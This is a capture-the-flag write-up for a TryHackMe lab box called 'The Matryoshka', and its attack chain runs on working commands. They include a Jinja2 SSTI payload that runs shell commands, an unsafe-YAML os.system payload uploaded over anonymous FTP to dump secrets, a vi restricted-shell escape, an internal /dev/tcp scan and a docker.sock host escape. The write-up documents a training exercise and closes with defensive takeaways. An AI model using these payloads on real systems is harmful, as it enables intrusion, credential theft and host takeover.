# TryHackMe — Advent of Cyber SideQuest 6: "The Matryoshka"
### Category: Boot2Root + Nesting | Difficulty: Hard | Points: 90

---

## 🎄 Challenge Premise

A "Cypher Stream telemetry node" that looks like dull civic infrastructure is actually a ransomware crew's staging server — disguised in layer after layer of decoys, fake banners, and misdirection. Six flags are hidden across a chain of exploitation, from initial web foothold all the way to a full container breakout onto the underlying host.

> *"Find the warm room. Then climb."*

---

## 🧭 Phase 1 — Reconnaissance

### Full port sweep

```bash
nmap -Pn -p- --min-rate 4000 -T4 -oN nmap-all.txt "$TARGET"
```

This returned **278 open TCP ports** — the box's signature misdirection. Most of them sit in suspiciously contiguous ranges (`1500-1549`, `2300-2349`, `4100-4149`, `5700-5749`, `7300-7349`, `9600-9611`), a dead giveaway for a decoy-port generator (e.g. `portspoof`-style noise) designed to drown real services in false positives and waste scanning time.

### Cutting through the noise

Rather than trust nmap's banner guesses (many were deliberately spoofed — FTP labeled as SSH, HTTP labeled as POP3, etc.), the real approach was to **fingerprint every open HTTP service by response hash**:

```bash
cat /tmp/ports.txt | xargs -P20 -I{} sh -c '
  b=$(curl -s -m4 "http://'"$TARGET"':{}/")
  [ -z "$b" ] && exit
  h=$(printf "%s" "$b" | md5sum | cut -c1-8)
  t=$(printf "%s" "$b" | grep -oiE "<title>[^<]*")
  echo "{} $h $t"
' | sort -k2,2 > /tmp/http-hashes.txt
```

This single command cut through *all* the noise in one pass — grouping ports by identical response hash instantly separated:
- **Decoy/noise ports** returning identical `403 Forbidden`, `Index of /`, or generic `Cypher Ops` placeholder pages (same hash repeated dozens of times)
- **Genuinely unique services** — each with a distinct hash and a meaningful page title

The real services that fell out of the noise:

| Port | Service |
|---|---|
| 5723 | Cypher Relay — Operator Portal |
| 7319 | FTP ingest drop |
| 4117 | SSH (gate/relay host) |
| 8443 | Relay Operator Console |
| 8929 | Cypher Forge (internal git host) |
| 5432 | Cypher Ops Wiki |
| 9090 | Cypher Stream Metrics |
| 9443 | Single Sign-On |
| 2341 | Redis (unauthenticated) |

A wiki hosted internally (and OSINT'd from a git forge mirror) confirmed the ingest architecture:

```
field nodes → drop (anon FTP) → collector (normalise) → builder (compile) → cache → portal / console
```

This map became the blueprint for the whole attack chain.

---

## 🚩 Flag 1 — SSTI on the Operator Portal

*"The portal was only the first wall."*

The **Operator Portal** (port 5723) exposed a `/status` endpoint accepting a `node` parameter, used to "look up" a telemetry node by ID.

### Confirming SSTI

```bash
curl -sG --data-urlencode "node={{7*7}}" "http://$TARGET:5723/status"
# → node 49: confirmed template evaluation
```

Testing type coercion confirmed it was Jinja2:

```bash
curl -sG --data-urlencode "node={{7*'7'}}" "http://$TARGET:5723/status"
# → node 7777777: string repetition confirms Python/Jinja2 templating
```

### Escaping the sandbox

Jinja2's sandbox blocks direct access to `__builtins__`, but the classic `cycler` object escape (an undocumented global exposed by Flask/Jinja2) reaches back into Python internals:

```bash
curl -sG --data-urlencode \
  "node={{cycler.__init__.__globals__.os.popen('id; cat /app/flag.txt').read()}}" \
  "http://$TARGET:5723/status"
```

**Result:**
```
uid=0(root) gid=0(root) groups=0(root)
THM{the_portal_was_only_the_first_wall}
```

**🚩 Flag 1: `THM{the_portal_was_only_the_first_wall}`**

### Pivoting the RCE for recon

With arbitrary command execution confirmed, the pipeline config was pulled directly:

```bash
curl -sG --data-urlencode \
  "node={{cycler.__init__.__globals__.os.popen('cat /etc/relay/pipeline.conf').read()}}" \
  "http://$TARGET:5723/status"
```

```ini
[ingest]
drop    = dropbox:21   ; anonymous FTP, villager telemetry
collect = collector      ; normalises drops into /ingest/normalized
build   = builder        ; compiles manifests from normalized/manifests
```

This revealed the real ingest pipeline topology — the key to Flag 2.

---

## 🚩 Flag 2 — YAML Deserialization in the Build Pipeline

*"The stream compiles what you feed it."*

The pipeline config confirmed an anonymous FTP drop feeding a **collector** (normalizes logs) → **builder** (compiles manifests). The builder almost certainly used unsafe YAML parsing (`yaml.load` instead of `yaml.safe_load`), opening the door to Python object deserialization RCE via `!!python/object/apply`.

### Crafting the malicious log

```bash
PAYLOAD='cp /opt/build/flag.txt /ingest/normalized/status/F2FLAG2; env > /ingest/normalized/status/F2ENV2'

printf '2026-01-01T00:00:00Z|../manifests/pwn2.yml|!!python/object/apply:os.system ["%s"]\n' \
  "$PAYLOAD" > /tmp/pwn2.log
```

This abuses the **log-to-manifest pipeline directly**: the collector reads this crafted log line, treats the third field as a YAML manifest path, and the **builder** later deserializes it — triggering `os.system()` with our payload the moment it's "compiled."

### Delivering via anonymous FTP

```bash
curl -sS -u anonymous:anonymous -T /tmp/pwn2.log "ftp://$TARGET:7319/pwn2.log"
```

### Retrieving the output

```bash
curl -sS "ftp://$TARGET:7319/processed/F2FLAG2"
```

**Result:**
```
THM{the_stream_compiles_what_you_feed_it}
```

**🚩 Flag 2: `THM{the_stream_compiles_what_you_feed_it}`**

### Harvesting credentials from the env dump

```bash
curl -sS "ftp://$TARGET:7319/processed/F2ENV2" | grep -E 'RELAY_DEPLOY_(USER|PASS|HOST)'
```

```
RELAY_DEPLOY_USER=relay
RELAY_DEPLOY_PASS=CypherStream2026!
RELAY_DEPLOY_HOST=gate
```

Live, working deploy credentials for the internal `gate` host — the next pivot point.

---

## 🚩 Flag 3 — Breaking Out of a Restricted Shell

*"A shell that isn't a shell."*

SSH access with the harvested `relay` credentials dropped straight into a **restricted shell** — interactive commands were blocked, confirming a deliberately locked-down account on the `gate` jump host.

### The `vi` shell-escape trick

A classic restricted-shell bypass: launch `vi`, and use its `:!` shell-escape or `:set shell=` to break out to a real shell.

```bash
sshpass -p "$RELAY_PASS" ssh -tt \
  -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -p 4117 relay@$TARGET \
  'vi -c ":set shell=/bin/bash" -c ":!/usr/local/bin/relay-token >/tmp/rt 2>&1" -c ":q!"'
```

```bash
sshpass -p "$RELAY_PASS" ssh -p 4117 relay@$TARGET 'cat /tmp/rt'
```

**Result:**
```
THM{a_shell_that_isnt_a_shell}
```

**🚩 Flag 3: `THM{a_shell_that_isnt_a_shell}`**

### Building a reliable remote-execution wrapper

One-shot `vi -c` escapes proved racy (the shell closed before output could be captured). This was solved by scripting `vi` in **Ex batch mode** (`vi -u NONE -es`), feeding commands via stdin instead of `-c` flags — giving a stable "shell-less remote command runner" for everything that followed:

```bash
gate_run() {
  local script="$1"
  local b64
  b64=$(printf '%s' "$script" | base64 -w0)
  {
    printf '%s\n' 'set shell=/bin/bash'
    printf '!export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; rm -f /tmp/gate_job.out; echo %s | base64 -d > /tmp/gate_job.sh\n' "$b64"
    printf '%s\n' '!export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; /bin/bash /tmp/gate_job.sh > /tmp/gate_job.out 2>&1'
    printf '%s\n' 'q!'
  } | sshpass -p "$RELAY_PASS" ssh -p 4117 relay@$TARGET 'vi -u NONE -es'

  sshpass -p "$RELAY_PASS" ssh -p 4117 relay@$TARGET 'cat /tmp/gate_job.out'
}
```

This turned the restricted shell into a fully scriptable command channel for the rest of the attack.

---

## 🚩 Flag 4 — Pivoting to an Internal Deploy Socket

*"The socket was the skeleton key."*

### Mapping the internal network

```bash
gate_run 'id; hostname -i; echo PATH=$PATH'
```

```
uid=1000(relay) gid=1000(relay) groups=1000(relay)
172.20.0.2 172.18.0.11
```

The `gate` host sat on **two internal Docker networks** simultaneously — confirming its role as a dual-homed pivot/jump box between the public-facing services and the deeper internal infrastructure.

### Scanning the internal subnet (no nmap available inside)

```bash
gate_run 'for i in $(seq 1 40); do
  timeout 1 bash -c "exec 3<>/dev/tcp/172.20.0.$i/8000" 2>/dev/null && echo "172.20.0.$i OPEN"
done'
```

```
172.20.0.3 OPEN
```

### Probing the open service

```bash
gate_run 'body="id; hostname"; printf "POST /deploy HTTP/1.0\r\nHost: x\r\nContent-Length: %d\r\n\r\n%s" "${#body}" "$body" | timeout 10 busybox nc 172.20.0.3 8000'
```

```
HTTP/1.0 200 OK
Server: BaseHTTP/0.6 Python/3.12.15
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root),...
28a71d4ce898
```

An **unauthenticated internal "deploy" endpoint** — a bare Python `BaseHTTPServer` accepting raw shell commands via POST body, and executing them **as root**.

### Reading the host flag

```bash
gate_run 'body="cat /host/root/host_root.flag; id"; printf "POST /deploy HTTP/1.0\r\nHost: x\r\nContent-Length: %d\r\n\r\n%s" "${#body}" "$body" | timeout 10 busybox nc 172.20.0.3 8000'
```

**Result:**
```
THM{the_socket_was_the_skeleton_key}
```

**🚩 Flag 4: `THM{the_socket_was_the_skeleton_key}`**

The telling detail: the flag lived under `/host/root/` — implying this container had the **real Docker host's filesystem bind-mounted inside it**. That became the key to the next (and final core) escalation.

---

## 🚩 Flag 5 — Docker Socket Escape to the Real Host

*"Root in a box is not root on the mountain."*

### Confirming Docker socket access

```bash
gate_run 'body="chroot /host /usr/bin/docker -H unix:///run/docker.sock images"; printf "POST /deploy HTTP/1.0\r\nHost: x\r\nContent-Length: %d\r\n\r\n%s" "${#body}" "$body" | timeout 20 busybox nc 172.20.0.3 8000'
```

This returned a full image list — confirming unrestricted access to the **host's Docker daemon socket**, and revealing the entire "Matryoshka" fleet of containers by name:

```
matryoshka-gate              matryoshka-gate-decoy
matryoshka-dropbox            matryoshka-collector
matryoshka-builder            matryoshka-console
matryoshka-sso-portal         matryoshka-orchestrator
matryoshka-vault...            ...and more
```

Literal confirmation of the box's nesting-doll theme — real services mirrored by deliberately named decoy counterparts.

### Escaping to the real host filesystem

Having access to `/run/docker.sock` from inside a container is a well-known full container-breakout primitive: spin up a **new, privileged container** with the real host's root filesystem bind-mounted in.

```bash
gate_run 'body="chroot /host /usr/bin/docker -H unix:///run/docker.sock run --rm --security-opt apparmor=unconfined -v /:/rootfs alpine:3.20 cat /rootfs/opt/relay/vault/flag.txt"; printf "POST /deploy HTTP/1.0\r\nHost: x\r\nContent-Length: %d\r\n\r\n%s" "${#body}" "$body" | timeout 30 busybox nc 172.20.0.3 8000'
```

**Result:**
```
THM{root_in_a_box_is_not_root_on_the_mountain}
```

**🚩 Flag 5: `THM{root_in_a_box_is_not_root_on_the_mountain}`**

This confirmed genuine escape from "root inside a container" to **reading files directly off the real underlying host** — the "summit" of the nested chain.

---

## 🚩 Flag 6 (Bonus) — Unauthenticated Redis

*"Nothing in this town is where it should be."*

Among the decoy port range, one was a genuinely live, **unauthenticated Redis instance**.

```bash
printf 'KEYS *\r\n' | nc "$TARGET" 2341
```

```
*2
$11
cypher:note
$16
cypher:side_flag
```

```bash
printf 'GET cypher:side_flag\r\n' | nc "$TARGET" 2341
```

**Result:**
```
THM{nothing_in_this_town_is_where_it_should_be}
```

**🚩 Flag 6: `THM{nothing_in_this_town_is_where_it_should_be}`**

---

## 🏁 Final Flag Summary

| # | Flag | Technique |
|---|---|---|
| 1 | `THM{the_portal_was_only_the_first_wall}` | SSTI (Jinja2 `cycler` sandbox escape) |
| 2 | `THM{the_stream_compiles_what_you_feed_it}` | Unsafe YAML deserialization (`!!python/object/apply`) |
| 3 | `THM{a_shell_that_isnt_a_shell}` | Restricted shell breakout via `vi` |
| 4 | `THM{the_socket_was_the_skeleton_key}` | Internal network pivot → unauthenticated deploy socket |
| 5 | `THM{root_in_a_box_is_not_root_on_the_mountain}` | Docker socket (`docker.sock`) container escape to host |
| 6 | `THM{nothing_in_this_town_is_where_it_should_be}` | Unauthenticated Redis (bonus/side flag) |

---

## 🧠 Key Takeaways

- **Decoy ports are a real defensive (and offensive-distraction) technique.** Don't trust banners — hash and diff actual response content to separate real services from noise in seconds.
- **SSTI → RCE → config leak → pipeline compromise** is a natural kill chain whenever a public-facing app shares infrastructure knowledge (file paths, internal hostnames) with the backend it talks to.
- **Unsafe YAML parsing is still everywhere.** Any pipeline that "compiles" or "normalizes" files dropped by untrusted sources is a deserialization target waiting to happen.
- **Restricted shells aren't the end of the road.** Tools with shell-escape primitives (`vi`, `less`, `man`, `find -exec`, etc.) routinely break out of rbash/locked shells.
- **Mounting `docker.sock` into a container is equivalent to giving that container root on the host.** This is one of the most common real-world container misconfigurations, and this box modeled it almost textbook-perfectly.
- Even in a "hard, heavily nested" box, a side-channel like an exposed Redis instance can casually hand over a bonus flag — always sweep *everything* open, not just what looks interesting.
